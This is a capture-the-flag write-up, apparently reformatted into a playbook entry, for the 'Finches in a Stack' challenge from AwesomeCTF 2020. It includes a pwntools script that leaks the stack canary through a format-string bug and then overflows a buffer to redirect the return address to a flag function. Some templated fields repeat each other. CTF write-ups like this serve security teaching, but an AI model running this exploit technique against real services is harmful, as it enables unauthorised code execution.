# Finches in a Stack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4B9AB1982208C64C`
> Repository: apoirrier/CTFs-writeups
> Original path: AwesomeCTF2020/PWN/FinchesStack.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/PWN/FinchesStack.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** AwesomeCTF 2020
**Difficulty:** 

## Description

Let's disassemble the binary with Ghidra. The main function calls the following function: There are a lot of vulnerabilities here: there is a first buffer overflow for buffer local22 = &ustack37 + 1 then there is a format string vulnerability which prints the content of this same buffer finally the buffer local29 can also be overflown. there is another function flag implemented which leak the flag. The issue is that canaray protection is enabled. With checksec, we remark that PIE is not enabled.

## Concept

Reproduce the documented solution for Finches in a Stack and recover the flag.

## Objective

Reproduce the documented solution for Finches in a Stack and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

python, pwntools, checksec, ghidra

## Phases

### exploitation: Solution

The format string vulnerability can leak the value of the canaray. Therefore we exploit it to leak the canary value and use it when we overflow the second buffer to overwrite the return address with flag address. Flag:

```python
from pwn import *

sh = remote('{target_ip}', 30709)

print(sh.recvuntil("name?").decode())

# Leak canary
offset = 11
payload = "%{}$p".format(offset)
sh.sendline(payload)

print(sh.recvuntil("you, ").decode(), end="")
canary = sh.recvuntil("!").decode()
print(canary)
canary = int(canary.split("!")[0], 16)

# Overflow
offset_canary = 4*6+1
offset_ret = 3*4
flag = 0x80491d2 # PIE not enabled
print(sh.recvuntil("canary?").decode())
payload = b" "*offset_canary + p32(canary) + b" "*offset_ret + p32(flag) + "".join([str(i)*4 for i in range(9)]).encode()

sh.sendline(payload)

sh.interactive()
```

**Expected:** return address with flag address.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `AwesomeCTF2020/PWN/FinchesStack.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/PWN/FinchesStack.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
